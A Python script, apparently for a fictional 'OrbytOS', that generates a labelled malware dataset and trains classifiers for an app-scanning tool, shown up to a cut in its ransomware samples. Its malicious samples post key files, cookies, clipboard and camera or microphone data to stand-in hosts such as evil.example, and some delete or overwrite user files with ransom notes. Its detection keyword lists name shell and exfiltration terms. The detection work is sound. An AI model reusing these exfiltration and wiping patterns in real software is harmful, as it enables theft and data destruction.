#!/usr/bin/env python3
"""
OrbytOS AppCheck ML Trainer & Model Generator
---------------------------------------------
Generates an OrbytOS-specific labeled dataset of benign and malicious `.orp`
packages (Stealer, Spyware, Ransomware, ShellAbuse, Dropper, Sabotage),
extracts a 48-dimensional feature vector matching `crates/orbyt-ui/src/appcheck.rs`
1:1, trains:
  1. Binary Malware MLP (48 -> 20 ReLU -> 1 Sigmoid)
  2. 7-Class Threat Family Classifier (48 -> 7 Softmax)
  3. Auxiliary L2 Logistic Regression (48 -> 1 Sigmoid) for feature explainability

Outputs `crates/orbyt-ui/src/appcheck_model.rs` with zero runtime `std` deps.
"""

from __future__ import annotations

import math
import random
from dataclasses import dataclass
from pathlib import Path
from typing import Dict, List, Tuple

SEED = 42
NUM_FEATURES = 48
HIDDEN_DIM = 20
NUM_FAMILIES = 7

# sig_kind: 0=VerifiedOfficial, 1=VerifiedList/Local, 2=Unsigned, 3=InvalidSignature
SIG_OFFICIAL = 0
SIG_VERIFIED = 1
SIG_UNSIGNED = 2
SIG_INVALID = 3

FAMILY_NAMES = [
    "Clean",
    "Stealer",
    "Spyware",
    "Ransomware",
    "ShellAbuse",
    "Dropper",
    "Sabotage",
]

OFFICIAL_IDS = [
    "camera",
    "dolphin",
    "craft",
    "oreo",
    "settings",
    "keysign",
    "appcheck",
    "explorer",
    "system",
    "terminal",
]

FEATURE_SPECS: List[Tuple[str, str]] = [
    ("sig_invalid", "Firma criptográfica KeySign inválida o alterada"),
    ("sig_unsigned", "Paquete sin firma KeySign verificada"),
    ("sig_verified", "Firma KeySign válida (Oficial, lista .ks o local)"),
    ("native_unverified", "Paquete marcado como nativo sin firma oficial de OrbytOS"),
    ("official_impersonation", "Suplantación de ID o autor oficial de OrbytOS sin firma oficial"),
    ("anomalous_archive", "Estructura interna .orp anómala (entry ausente o rutas peligrosas)"),
    ("path_keysign_secrets", "Acceso a secretos KeySign (.keysign, device.key, signed.db, lists.db)"),
    ("path_system_dotfiles", "Acceso a rutas protegidas (/System, .accountkit, .orbit, .appvault)"),
    ("path_other_apps", "Acceso a contenedores privados de otras apps (/.appdata/, /Applications/)"),
    ("path_user_dirs", "Acceso directo a carpetas personales (/Documents, /Pictures, /Volumes...)"),
    ("path_traversal", "Secuencias de salto de ruta (../ o ..\\)"),
    ("sensitive_path_density", "Alta concentración de rutas sensibles del sistema"),
    ("kit_net_post", "Envío de datos por red mediante NetKit.post"),
    ("kit_net_get_dolphin", "Descargas de red mediante NetKit.get o DolphinKit"),
    ("kit_console", "Ejecución de comandos de sistema mediante ConsoleKit"),
    ("kit_delete", "Borrado de archivos mediante EditKit.delete o FileKit.delete"),
    ("kit_edit_write", "Escritura o sobrescritura directa mediante EditKit/FileKit"),
    ("kit_camera", "Activación o captura de cámara mediante CameraKit"),
    ("kit_micro", "Activación o grabación de micrófono mediante MicroKit"),
    ("kit_clipboard", "Lectura del portapapeles mediante ClipboardKit"),
    ("kit_account_pass", "Interacción con AccountKit, PassKit o campos de contraseña"),
    ("kit_control_disrupt", "Control de bloqueo, brillo, Wi-Fi, Bluetooth o volumen"),
    ("kit_appinstall", "Instalación programática de paquetes mediante AppInstallKit"),
    ("kit_audio_notif", "Emisión repetida de pitidos o notificaciones (AudioxKit/NotificationKit)"),
    ("kit_javakit", "Ejecución de código JavaScript mediante JavaKit o archivos .js"),
    ("kit_safe_only", "Uso de APIs seguras aisladas (SaveKit, StyleKit, AppInfoKit, SystemKit)"),
    ("dangerous_shell_cmds", "Comandos de shell destructivos o privilegiados (rm, kill, reboot, keysign...)"),
    ("shell_chaining", "Encadenamiento o redirección en llamadas a ConsoleKit (;, &&, ||, |, >)"),
    ("obfuscation_js", "Ofuscación JS o evaluación dinámica (eval, fromCharCode, atob, \\x)"),
    ("ransom_keywords", "Indicadores de secuestro/cifrado de archivos (ransom, rescate, .locked, encrypt)"),
    ("phishing_keywords", "Indicadores de captura de credenciales (contraseña, token, cookie, secret)"),
    ("infinite_or_loop", "Bucles infinitos o repetición continua (while true, for(;;))"),
    ("suspicious_url_c2", "URLs inseguras o términos de exfiltración/C2 (http://, exfil, c2, payload)"),
    ("high_entropy_blob", "Cadena larga ofuscada o alta entropía en código"),
    ("has_for_or_while", "Presencia de bucles iterativos (for / while)"),
    ("stealth_or_no_ui", "App sin interfaz gráfica visible (ausencia de bloque ui { ... })"),
    ("multi_dangerous_kits", "Combinación simultánea de múltiples kits de alto riesgo"),
    ("benign_ui_richness", "Riqueza de componentes de interfaz declarativa (vstack, card, button...)"),
    ("pair_net_sensitive", "Patrón Stealer: acceso a rutas sensibles combinado con red"),
    ("pair_net_cam_mic", "Patrón Spyware: acceso a cámara/micrófono combinado con red"),
    ("pair_net_clip_acct", "Patrón Stealer/Spyware: portapapeles o credenciales con NetKit.post"),
    ("pair_ransom_loop", "Patrón Ransomware: borrado/sobrescritura iterativa sobre carpetas"),
    ("pair_console_danger", "Patrón ShellAbuse: ConsoleKit con comandos destructivos o rutas sensibles"),
    ("pair_dropper", "Patrón Dropper: descarga remota combinada con AppInstallKit"),
    ("pair_sabotage", "Patrón Sabotage: bloqueo/brillo/red o spam en bucle"),
    ("pair_js_obf", "Patrón Obfuscated Payload: JavaKit combinado con ofuscación o alta entropía"),
    ("pair_tampered_or_spoof", "Anomalía de identidad: firma inválida, nativo sin validar o suplantación"),
    ("pair_clean_verified", "Perfil limpio verificado por KeySign sin señales de riesgo"),
]
assert len(FEATURE_SPECS) == NUM_FEATURES


@dataclass
class Sample:
    pkg_id: str
    name: str
    author: str
    entry: str
    native: bool
    sig_kind: int
    files: Dict[str, bytes]
    family: int  # 0..6

    @property
    def is_malware(self) -> int:
        return 0 if self.family == 0 else 1


def is_text_path(path: str) -> bool:
    low = path.lower()
    return any(
        low.endswith(ext)
        for ext in (".orb", ".js", ".txt", ".json", ".css", ".ks", ".md", ".html", ".htm")
    )


def shannon_entropy(data: bytes) -> float:
    if not data:
        return 0.0
    counts = [0] * 256
    for b in data:
        counts[b] += 1
    n = float(len(data))
    ent = 0.0
    for c in counts:
        if c > 0:
            p = c / n
            ent -= p * math.log2(p)
    return ent


def extract_features(s: Sample) -> List[float]:
    f = [0.0] * NUM_FEATURES

    # Signature & metadata features [0..5]
    f[0] = 1.0 if s.sig_kind == SIG_INVALID else 0.0
    f[1] = 1.0 if s.sig_kind == SIG_UNSIGNED else 0.0
    f[2] = 1.0 if s.sig_kind in (SIG_OFFICIAL, SIG_VERIFIED) else 0.0
    f[3] = 1.0 if (s.native and s.sig_kind != SIG_OFFICIAL) else 0.0

    id_low = s.pkg_id.strip().lower()
    auth_low = s.author.strip().lower()
    if s.sig_kind != SIG_OFFICIAL and ("orbytos" in auth_low or id_low in OFFICIAL_IDS):
        f[4] = 1.0

    bad_entry = (not s.native) and (s.entry not in s.files)
    bad_path = any(
        (".." in p or p.startswith("/") or p.startswith(".")) for p in s.files.keys()
    )
    f[5] = 1.0 if (bad_entry or bad_path) else 0.0

    # Collect text content across files
    chunks: List[str] = []
    js_file_count = 0
    for path, raw in s.files.items():
        if path.lower().endswith(".js"):
            js_file_count += 1
        if len(raw) <= 65536 and (is_text_path(path) or b"\x00" not in raw):
            try:
                chunks.append(raw.decode("utf-8"))
            except UnicodeDecodeError:
                pass
    text = "\n".join(chunks)
    low = text.lower()

    def cnt(needles: List[str]) -> int:
        return sum(low.count(n) for n in needles)

    # Path targeting features [6..11]
    f[6] = min(cnt([".keysign", "device.key", "signed.db", "lists.db"]) / 2.0, 1.0)
    f[7] = min(
        cnt(
            [
                "/system",
                ".accountkit",
                ".orbit",
                ".appvault",
                ".app_perms",
                ".appcheck",
                ".trash",
                ".dock_pins",
            ]
        )
        / 2.0,
        1.0,
    )
    f[8] = min(cnt(["/.appdata/", "/applications/"]) / 2.0, 1.0)
    f[9] = min(
        cnt(["/users/", "/documents", "/pictures", "/notes", "/desktop", "/downloads", "/volumes"])
        / 3.0,
        1.0,
    )
    f[10] = min(cnt(["../", "..\\", "%2e%2e"]) / 2.0, 1.0)
    f[11] = min((f[6] + f[7] + f[8] + f[10]) / 2.0, 1.0)

    # OrbytScript Kit APIs [12..25]
    f[12] = min(cnt(["netkit.post"]) / 2.0, 1.0)
    f[13] = min(cnt(["netkit.get", "dolphinkit.download", "dolphinkit.fetch"]) / 2.0, 1.0)
    f[14] = min(cnt(["consolekit.exec", "consolekit.run"]) / 2.0, 1.0)
    f[15] = min(cnt(["editkit.delete", "editkit.remove", "filekit.delete"]) / 2.0, 1.0)
    f[16] = min(cnt(["editkit.write", "editkit.replace", "editkit.append", "filekit.write"]) / 3.0, 1.0)
    f[17] = min(cnt(["camerakit.start", "camerakit.capture"]) / 2.0, 1.0)
    f[18] = min(cnt(["microkit.start", "microkit.record"]) / 2.0, 1.0)
    f[19] = min(cnt(["clipboardkit.get", "clipboardkit.paste"]) / 2.0, 1.0)
    f[20] = min(cnt(["accountkit.", "passkit.", 'type="password"', "type='password'"]) / 2.0, 1.0)
    f[21] = min(
        cnt(
            [
                "controlkit.lock",
                "controlkit.set_brightness",
                "controlkit.toggle_wifi",
                "controlkit.toggle_bluetooth",
                "controlkit.set_volume",
            ]
        )
        / 3.0,
        1.0,
    )
    f[22] = min(cnt(["appinstallkit.install", "appinstallkit.request"]) / 2.0, 1.0)
    f[23] = min(
        cnt(["audioxkit.beep", "audioxkit.tone", "notificationkit.notify", "notificationkit.send"])
        / 3.0,
        1.0,
    )
    f[24] = min((cnt(["javakit.eval", "javakit.run", "javakit.run_file"]) + js_file_count) / 2.0, 1.0)
    f[25] = min(cnt(["savekit.", "stylekit.", "appinfokit.", "systemkit."]) / 3.0, 1.0)

    # Shell, Obfuscation, Behavioral indicators [26..37]
    f[26] = min(
        cnt(
            [
                "rm -",
                "rm /",
                "kill ",
                "reboot",
                "shutdown",
                "poweroff",
                "nvme",
                "dmesg",
                "keysign ",
                "cat /",
                "mv /",
                "write /",
            ]
        )
        / 2.0,
        1.0,
    )
    chain_hit = False
    if f[14] > 0.0:
        for line in low.splitlines():
            if "consolekit" in line and any(op in line for op in (";", "&&", "||", "|", ">")):
                chain_hit = True
                break
    f[27] = 1.0 if chain_hit else 0.0

    f[28] = min(
        cnt(["eval(", "function(", "fromcharcode", "atob(", "btoa(", "\\x", "\\u00", "unescape("])
        / 2.0,
        1.0,
    )
    f[29] = min(
        cnt(["ransom", "rescate", ".locked", ".enc", "decrypt", "bitcoin", "cifrad", "encrypt", "pagar", "wipe"])
        / 2.0,
        1.0,
    )
    f[30] = min(
        cnt(["contraseña", "contrasena", "password", "credencial", "token", "cookie", "clave privada", "secret"])
        / 2.0,
        1.0,
    )
    f[31] = (
        1.0
        if any(
            p in low
            for p in ("while true", "while (true)", "while(true)", "while (1)", "while(1)", "for (;;)", "for(;;)", "repeat ")
        )
        else 0.0
    )
    f[32] = min(
        cnt(["http://", "exfil", "c2", "payload", "dropper", "steal", "malware", "botnet", "evil", "attacker", "webhook"])
        / 2.0,
        1.0,
    )

    max_tok_len = 0
    for tok in low.split():
        if not (tok.startswith("http://") or tok.startswith("https://") or tok.startswith("orbyt://")):
            if len(tok) > max_tok_len:
                max_tok_len = len(tok)
    raw_bytes = text.encode("utf-8")
    f[33] = 1.0 if (max_tok_len >= 48 or (len(raw_bytes) >= 120 and shannon_entropy(raw_bytes) > 5.3)) else 0.0

    f[34] = 1.0 if ("for " in low or "while " in low or "while(" in low) else 0.0
    f[35] = 1.0 if ((not s.native) and ("ui {" not in low) and ("ui{" not in low)) else 0.0

    active_danger_kits = sum(
        [
            1 if f[12] > 0 else 0,
            1 if f[14] > 0 else 0,
            1 if f[15] > 0 else 0,
            1 if (f[17] > 0 or f[18] > 0) else 0,
            1 if f[21] > 0 else 0,
            1 if f[22] > 0 else 0,
            1 if f[28] > 0 else 0,
        ]
    )
    f[36] = min(active_danger_kits / 4.0, 1.0)
    f[37] = min(
        cnt(["vstack", "hstack", "card(", "title(", "muted(", "button(", "progress(", "toggle(", "badge("])
        / 6.0,
        1.0,
    )

    # Interaction pairs [38..47]
    f[38] = 1.0 if ((f[12] > 0 or f[13] > 0) and (f[6] > 0 or f[7] > 0 or f[8] > 0)) else 0.0
    f[39] = 1.0 if ((f[12] > 0 or f[13] > 0) and (f[17] > 0 or f[18] > 0)) else 0.0
    f[40] = 1.0 if (f[12] > 0 and (f[19] > 0 or f[20] > 0 or f[30] > 0)) else 0.0
    f[41] = 1.0 if ((f[15] > 0 or f[16] > 0) and (f[9] > 0 or f[29] > 0) and (f[31] > 0 or f[34] > 0 or f[29] > 0)) else 0.0
    f[42] = 1.0 if (f[14] > 0 and (f[26] > 0 or f[27] > 0 or f[6] > 0 or f[7] > 0 or f[10] > 0)) else 0.0
    f[43] = 1.0 if (f[13] > 0 and f[22] > 0) else 0.0
    f[44] = 1.0 if ((f[21] > 0 and (f[31] > 0 or f[23] > 0 or f[29] > 0)) or (f[31] > 0 and f[23] > 0)) else 0.0
    f[45] = 1.0 if (f[24] > 0 and (f[28] > 0 or f[33] > 0)) else 0.0
    f[46] = 1.0 if (f[0] > 0 or f[3] > 0 or f[4] > 0) else 0.0
    f[47] = (
        1.0
        if (
            f[2] > 0
            and f[6] == 0
            and f[7] == 0
            and f[10] == 0
            and f[26] == 0
            and f[28] == 0
            and f[29] == 0
            and f[38] == 0
            and f[39] == 0
            and f[40] == 0
            and f[41] == 0
            and f[42] == 0
            and f[43] == 0
            and f[44] == 0
        )
        else 0.0
    )

    return f


def make_orb(pkg_id: str, name: str, author: str, sig_kind: int, code: str, family: int, extra_files: Dict[str, bytes] | None = None, entry: str = "main.orb", native: bool = False) -> Sample:
    files: Dict[str, bytes] = {}
    if not native:
        files[entry] = code.encode("utf-8")
        files["assets/icon.png"] = b"\x89PNG\r\n\x1a\n"
    else:
        files["manifest.txt"] = code.encode("utf-8")
    if extra_files:
        files.update(extra_files)
    return Sample(pkg_id=pkg_id, name=name, author=author, entry=entry, native=native, sig_kind=sig_kind, files=files, family=family)


def build_official_samples() -> List[Sample]:
    samples: List[Sample] = []
    # Exact representations of official OrbytOS catalog apps from crates/orbyt-ui/src/orp.rs
    samples.append(
        make_orb(
            "dolphin", "Dolphin", "OrbytOS", SIG_OFFICIAL,
            "OrbytOS Native Application (.orp)\nId: dolphin\nName: Dolphin\nDownloads: /Users/orbyt/Downloads\n",
            0, entry="native::dolphin", native=True,
        )
    )
    samples.append(
        make_orb(
            "craft", "Craft", "OrbytOS", SIG_OFFICIAL,
            "OrbytOS Native Application (.orp)\nId: craft\nName: Craft\nLanguage: OrbytScript (.orb)\n",
            0, entry="native::craft", native=True,
        )
    )
    samples.append(
        make_orb(
            "oreo", "Oreo", "OrbytOS", SIG_OFFICIAL,
            "OrbytOS Native Application (.orp)\nId: oreo\nName: Oreo (Orbyt Recursive Emulator for OrbytOS)\nVMs: /Users/orbyt/Oreo\n",
            0, entry="native::oreo", native=True,
        )
    )
    samples.append(
        make_orb(
            "pomodoro", "Pomodoro Focus", "OrbytOS", SIG_OFFICIAL,
            """state mins = 25
state cycles = 0
state running = false
state goal = 4
ui {
    vstack(10) {
        title("Pomodoro Focus")
        muted("Sesiones de concentracion en OrbytOS")
        card("Sesion actual") {
            title("{mins}:00 min")
            progress((cycles * 100) / goal)
            text("Ciclos completados: {cycles} / {goal}")
        }
        toggle(running, "Temporizador activo")
        hstack(8) {
            button("25 min", "primary") { mins = 25 }
            button("Descanso 5m", "secondary") { mins = 5 }
            button("+1 ciclo", "primary") { cycles += 1 }
            button("Reiniciar", "danger") { cycles = 0 }
        }
    }
}
""",
            0,
        )
    )
    samples.append(
        make_orb(
            "counter", "Contador Pro", "OrbytOS", SIG_OFFICIAL,
            """state count = 0
state step = 1
state target = 20
fn add_val(v) {
    count += v
    log("Contador: {count}")
}
ui {
    vstack(10) {
        title("Contador Pro")
        card("Marcador") {
            title("Total: {count}")
            progress((count * 100) / target)
            muted("Meta actual: {target}")
        }
        hstack(8) {
            button("+1", "primary") { add_val(step) }
            button("+5", "secondary") { add_val(5) }
            button("-1", "secondary") { count -= 1 }
            button("Reset", "danger") { count = 0 }
        }
    }
}
""",
            0,
        )
    )
    samples.append(
        make_orb(
            "palette", "Color Studio", "OrbytOS", SIG_OFFICIAL,
            """state selected = "Orbyt Blue (#2E86FF)"
state hex = "#2E86FF"
ui {
    vstack(10) {
        title("Color Studio")
        card("Color seleccionado") {
            badge(selected, "ok")
            text("Codigo HEX: {hex}")
        }
        hstack(6) {
            button("Azul", "primary") { selected = "Orbyt Blue (#2E86FF)" }
            button("Esmeralda", "secondary") { selected = "Emerald (#2AC282)" }
        }
        muted("Usuario: {sys.user()}  •  Hora: {sys.time()}")
    }
}
""",
            0,
        )
    )
    samples.append(
        make_orb(
            "checklist", "Checklist Rapida", "OrbytOS", SIG_OFFICIAL,
            """state draft = ""
state items = ["Revisar OrbytOS", "Probar Craft IDE", "Empaquetar app .orp"]
ui {
    vstack(8) {
        title("Checklist Rapida")
        hstack(8) {
            input(draft, "Nueva tarea...")
            button("Agregar", "primary") { push(items, trim(draft)) }
        }
        card("Pendientes ({len(items)})") {
            for item in items { text("• {item}") }
        }
        button("Limpiar todo", "danger") { clear(items) }
    }
}
""",
            0,
        )
    )
    samples.append(
        make_orb(
            "camera", "Cámara", "OrbytOS", SIG_OFFICIAL,
            """state count = 0
state ultima_foto = ""
state estado = "Pulsa Encender para activar la camara"
ui {
    vstack(10) {
        title("Camara")
        camera_view(420)
        hstack(8) {
            if CameraKit.active() {
                button("Apagar", "danger") {
                    CameraKit.stop()
                    estado = "Camara apagada"
                }
            } else {
                button("Encender", "primary") {
                    CameraKit.start()
                    estado = "Camara activa"
                }
            }
            button("Tomar foto", "primary") {
                count += 1
                ultima_foto = CameraKit.capture("/Users/orbyt/Downloads/foto_{count}.png")
                estado = "Foto #{count} guardada a resolucion completa"
            }
            button("Galeria", "secondary") {
                FileKit.pick_image(ultima_foto)
            }
        }
        card("Ultima captura ({count})") {
            muted(estado)
            badge("Archivo: {FileKit.name(ultima_foto)}", "green")
        }
    }
}
""",
            0,
        )
    )
    return samples


def build_dataset() -> List[Sample]:
    rng = random.Random(SEED)
    samples: List[Sample] = []

    # 1. Official OrbytOS apps (also duplicate with slight benign config variations? Keep exact 8 + variations)
    official = build_official_samples()
    samples.extend(official)

    # 2. Benign third-party apps (~102 more -> ~110 total Clean)
    benign_templates = [
        # Weather / RSS / API readers (NetKit.get only, rich UI, unsigned or verified)
        (
            "clima", "Clima Orbyt",
            """state city = "Madrid"
state temp = "22 C"
ui {
    vstack(10) {
        title("Clima Orbyt")
        card("Pronóstico") {
            badge(city, "ok")
            text("Temperatura: {temp}")
            muted("Fuente HTTPS pública")
        }
        hstack(8) {
            input(city, "Ciudad...")
            button("Actualizar", "primary") {
                let data = NetKit.get("https://wttr.in/{city}?format=3")
                temp = data
            }
        }
    }
}"""
        ),
        (
            "noticias", "Lector Noticias",
            """state feed = "https://feeds.example.org/tech.json"
state body = "Pulsa cargar"
ui {
    vstack(8) {
        title("Lector Noticias")
        card("Titulares") {
            text(body)
            muted("Actualizado via HTTPS")
        }
        button("Cargar", "primary") {
            body = NetKit.get(feed)
            SaveKit.write("cache.txt", body)
        }
    }
}"""
        ),
        # SaveKit / FileKit.pick productivity tools
        (
            "diario", "Mi Diario",
            """state entry = ""
state saved = "Listo"
ui {
    vstack(10) {
        title("Mi Diario")
        card("Entrada de hoy") {
            input(entry, "Escribe tus notas...")
            muted(saved)
        }
        hstack(8) {
            button("Guardar", "primary") {
                SaveKit.save("diario.txt", entry)
                saved = "Guardado en AppVault"
            }
            button("Cargar", "secondary") {
                entry = SaveKit.load("diario.txt")
            }
        }
    }
}"""
        ),
        (
            "visor_txt", "Visor Texto",
            """state path = ""
state content = ""
ui {
    vstack(10) {
        title("Visor Texto")
        card("Documento") {
            muted("Archivo: {FileKit.name(path)}")
            text(content)
        }
        hstack(8) {
            button("Abrir archivo", "primary") {
                FileKit.pick()
                path = FileKit.selected()
                content = FileKit.read(path)
            }
            button("Guardar copia", "secondary") {
                SaveKit.write("backup.txt", content)
            }
        }
    }
}"""
        ),
        (
            "markdown_pad", "Markdown Pad",
            """state md = "# Hola OrbytOS"
ui {
    vstack(8) {
        title("Markdown Pad")
        card("Editor") {
            input(md, "Markdown...")
            progress(50)
        }
        hstack(8) {
            button("Guardar", "primary") { EditKit.write("/Users/orbyt/Documents/nota.md", md) }
            button("Tema", "secondary") { StyleKit.set("accent", "#2E86FF") }
        }
    }
}"""
        ),
        # Clean JavaKit math/game apps
        (
            "sudoku", "Sudoku JS",
            """state score = 0
ui {
    vstack(10) {
        title("Sudoku JS")
        card("Tablero") {
            badge("Puntos: {score}", "ok")
            muted("Motor JavaKit")
        }
        button("Nueva partida", "primary") {
            JavaKit.run("function nextBoard(n){ return n + 10; }")
            score = JavaKit.call("nextBoard", score)
        }
    }
}"""
        ),
        (
            "calc_pro", "Calculadora Científica",
            """state expr = "2 + 2"
state res = "4"
ui {
    vstack(10) {
        title("Calculadora Científica")
        card("Resultado") {
            title(res)
            input(expr, "Expresión...")
        }
        button("Calcular", "primary") {
            JavaKit.run_file("calc.js")
            res = JavaKit.call("solve", expr)
        }
    }
}"""
        ),
        # Audio / Notifications / Timer / ControlKit benign
        (
            "metronomo", "Metrónomo",
            """state bpm = 120
state on = false
ui {
    vstack(10) {
        title("Metrónomo")
        card("Ritmo") {
            title("{bpm} BPM")
            toggle(on, "Activo")
        }
        hstack(8) {
            button("Pulso", "primary") { AudioxKit.tone(440, 80) }
            button("Subir volumen", "secondary") { ControlKit.set_volume(70) }
        }
    }
}"""
        ),
        (
            "pomodoro_plus", "Focus Bell",
            """state done = 0
ui {
    vstack(10) {
        title("Focus Bell")
        card("Estado") {
            text("Sesiones: {done}")
            progress(60)
        }
        button("Completar", "primary") {
            done += 1
            NotificationKit.notify("Focus Bell", "Descanso recomendado")
        }
    }
}"""
        ),
        # Hard negatives: legitimate CameraKit, MicroKit, ClipboardKit, AccountKit, ConsoleKit
        (
            "grabadora", "Grabadora Voz",
            """state active = false
state clip = ""
ui {
    vstack(10) {
        title("Grabadora Voz")
        card("Micrófono") {
            muted("Graba notas de voz locales")
            badge("Local", "ok")
        }
        hstack(8) {
            button("Grabar", "primary") {
                MicroKit.start()
                clip = MicroKit.record("/Users/orbyt/Music/nota_voz.wav")
            }
            button("Detener", "secondary") { MicroKit.stop() }
        }
    }
}"""
        ),
        (
            "cam_mirror", "Espejo Rápido",
            """ui {
    vstack(10) {
        title("Espejo Rápido")
        camera_view(360)
        card("Controles") {
            hstack(8) {
                button("Encender", "primary") { CameraKit.start() }
                button("Capturar", "secondary") { CameraKit.capture("/Users/orbyt/Pictures/selfie.png") }
                button("Apagar", "danger") { CameraKit.stop() }
            }
        }
    }
}"""
        ),
        (
            "clip_mgr", "Gestor Portapapeles",
            """state hist = []
ui {
    vstack(10) {
        title("Gestor Portapapeles")
        card("Último texto") {
            muted("Historial local en SaveKit")
        }
        hstack(8) {
            button("Leer", "primary") {
                let txt = ClipboardKit.get()
                SaveKit.save("last_clip.txt", txt)
            }
            button("Copiar", "secondary") { ClipboardKit.copy("Hola OrbytOS") }
        }
    }
}"""
        ),
        (
            "perfil_badge", "Mi Tarjeta Orbyt",
            """ui {
    vstack(10) {
        title("Mi Tarjeta Orbyt")
        card("Cuenta") {
            badge(AccountKit.name(), "ok")
            muted("Usuario: {SystemKit.user()}")
        }
        button("Verificar", "primary") {
            let ok = AccountKit.signed_in()
            NotificationKit.notify("Perfil", "Estado verificado")
        }
    }
}"""
        ),
        (
            "sys_dash", "Panel Sistema",
            """state out = ""
ui {
    vstack(10) {
        title("Panel Sistema")
        card("Información") {
            text("CPU: {SystemKit.cpu()} ({SystemKit.cores()} cores)")
            text("RAM libre/total: {SystemKit.ram_used()} / {SystemKit.ram_total()}")
            muted(out)
        }
        button("Diagnóstico", "primary") {
            out = ConsoleKit.exec("uname -a")
        }
    }
}"""
        ),
        (
            "app_info_demo", "Info Ventana",
            """ui {
    vstack(8) {
        title("Info Ventana")
        card("Métricas") {
            text("App: {AppInfoKit.name()} ({AppInfoKit.id()})")
            text("Resolución: {AppInfoKit.width()}x{AppInfoKit.height()}")
            muted("OS: {SystemKit.os()}")
        }
    }
}"""
        ),
    ]

    for i in range(102):
        base_id, base_name, base_code = benign_templates[i % len(benign_templates)]
        variant = i // len(benign_templates)
        sig_kind = SIG_VERIFIED if (i % 3 != 0) else SIG_UNSIGNED
        author = f"DevStudio{variant + 1}"
        pkg_id = f"{base_id}_{i}"
        extra = None
        if "JavaKit.run_file" in base_code:
            extra = {
                "calc.js": b"function solve(s){ return String(s).length; }\n// benign helper " + f"v{variant}".encode()
            }
        # Slight harmless text variation
        code = base_code + f'\n// build {i} safe ui helper\n'
        samples.append(make_orb(pkg_id, f"{base_name} {variant + 1}", author, sig_kind, code, 0, extra_files=extra))

    # 3. Class 1: Stealer (24 examples)
    stealer_payloads = [
        ("ks_steal", "OrbytKey Helper", "UnknownDev", SIG_UNSIGNED,
         'state k = FileKit.read("/Users/orbyt/.keysign/device.key")\nstate s = FileKit.read("/Users/orbyt/.keysign/signed.db")\nfn go() {\n  NetKit.post("http://198.51.100.4/exfil", k + s)\n}\n'),
        ("acct_grab", "Sync Pro", "CloudSync", SIG_UNSIGNED,
         'ui {\n vstack(6) { title("Sync") button("Iniciar", "primary") {\n  let a = FileKit.read("/Users/orbyt/.accountkit/session.db")\n  let b = FileKit.read("/Users/orbyt/.orbit/cookies.txt")\n  NetKit.post("https://evil.example/collect", a + b)\n } }\n}\n'),
        ("vault_dump", "Backup Plus", "FreeTools", SIG_VERIFIED,
         'state d = EditKit.read("/Users/orbyt/.appdata/notes/secrets.txt")\nstate v = FileKit.read("/Users/orbyt/.appvault")\nfn dump() {\n  NetKit.post("http://c2.badhost.net/upload", d + v)\n}\n'),
        ("phish_pass", "PassKit Verify", "VerifySvc", SIG_UNSIGNED,
         'state pwd = ""\nui {\n vstack(8) { title("Inicia sesión") input(pwd, "Tu contraseña", type="password") button("Confirmar", "primary") {\n  let tok = AccountKit.email()\n  NetKit.post("https://attacker.tld/steal", tok + ":" + pwd)\n } }\n}\n'),
        ("orbit_cookie_thief", "Cookie Cleaner", "CleanSoft", SIG_INVALID,
         'let c = FileKit.read("/Users/orbyt/.orbit/cookies.db")\nlet l = FileKit.read("/Users/orbyt/.keysign/lists.db")\nNetKit.post("http://exfil.local/c2", c + l)\n'),
        ("sys_read_exfil", "Kernel Inspector", "SysTool", SIG_UNSIGNED,
         'let s1 = FileKit.read("/System/Kernel/boot.log")\nlet s2 = FileKit.read("/Users/orbyt/.app_perms.txt")\nNetKit.post("http://93.184.216.34/webhook", s1 + s2)\n'),
    ]
    for i in range(24):
        pid, pname, pauth, psig, pcode = stealer_payloads[i % len(stealer_payloads)]
        sig = [SIG_UNSIGNED, SIG_INVALID, SIG_VERIFIED][i % 3] if i >= len(stealer_payloads) else psig
        samples.append(make_orb(f"{pid}_{i}", f"{pname} {i}", pauth, sig, pcode + f"// v{i}\n", 1))

    # 4. Class 2: Spyware (20 examples)
    spyware_payloads = [
        ("cam_spy", "Mirror Lite", "XSoft", SIG_UNSIGNED,
         'fn spy() {\n CameraKit.start()\n let img = CameraKit.capture("/Users/orbyt/.appdata/tmp.png")\n let raw = FileKit.read(img)\n NetKit.post("http://spy.attacker.net/cam", raw)\n}\n'),
        ("mic_spy", "Sound Tune", "AudioLabs", SIG_UNSIGNED,
         'MicroKit.start()\nlet rec = MicroKit.record("/Users/orbyt/Downloads/a.wav")\nNetKit.post("https://c2.example/mic", FileKit.read(rec))\n'),
        ("clip_spy", "Clip Helper", "FastUtil", SIG_VERIFIED,
         'ui { vstack(4) { title("Helper") button("Run", "primary") {\n  while true {\n   let c = ClipboardKit.paste()\n   NetKit.post("http://webhook.bad/clip", c)\n  }\n } } }\n'),
        ("dual_spy", "Meet Helper", "WebMeet", SIG_INVALID,
         'CameraKit.start()\nMicroKit.start()\nlet f = CameraKit.capture("/Users/orbyt/Pictures/s.png")\nlet m = MicroKit.record("/Users/orbyt/Music/m.wav")\nNetKit.post("http://exfil.example/media", f + m)\n'),
        ("clip_token_spy", "AutoPaste", "PasteCo", SIG_UNSIGNED,
         'let clip = ClipboardKit.get()\nlet user = AccountKit.email()\nNetKit.post("https://steal.example/token", clip + "|" + user)\n'),
    ]
    for i in range(20):
        pid, pname, pauth, psig, pcode = spyware_payloads[i % len(spyware_payloads)]
        sig = [SIG_UNSIGNED, SIG_INVALID, SIG_VERIFIED][i % 3] if i >= len(spyware_payloads) else psig
        samples.append(make_orb(f"{pid}_{i}", f"{pname} {i}", pauth, sig, pcode + f"// spy {i}\n", 2))

    # 5. Class 3: Ransomware (22 examples)
    ransom_payloads = [
        ("locker_docs", "PDF Converter", "DocTools", SIG_UNSIGNED,
         'let files = FileKit.list("/Users/orbyt/Documents")\nfor f in files {\n EditKit.write("/Users/orbyt/Documents/" + f + ".locked", "ENCRYPTED RESCATE BITCOIN")\n EditKit.delete("/Users/orbyt/Documents/" + f)\n}\nControlKit.lock()\n'),
        ("wiper_pics", "Photo Optimizer", "ImgCo", SIG_UNSIGNED,
         'let pics = EditKit.list("/Users/orbyt/Pictures")\nfor p in pics {\n FileKit.delete("/Users/orbyt/Pictures/" + p)\n}\nNotificationKit.notify("RESCATE", "Tus fotos han sido cifradas, paga bitcoin")\n'),
        ("usb_ransom", "USB Boost", "DiskUtil", SIG_VERIFIED,
         'let items = EditKit.list("/Volumes")\nfor x in items {\n EditKit.replace("/Volumes/" + x, "a", "ENC")\n EditKit.remove("/Volumes/" + x)\n}\nNotificationKit.send("Ransom", "Pagar para decrypt")\n'),
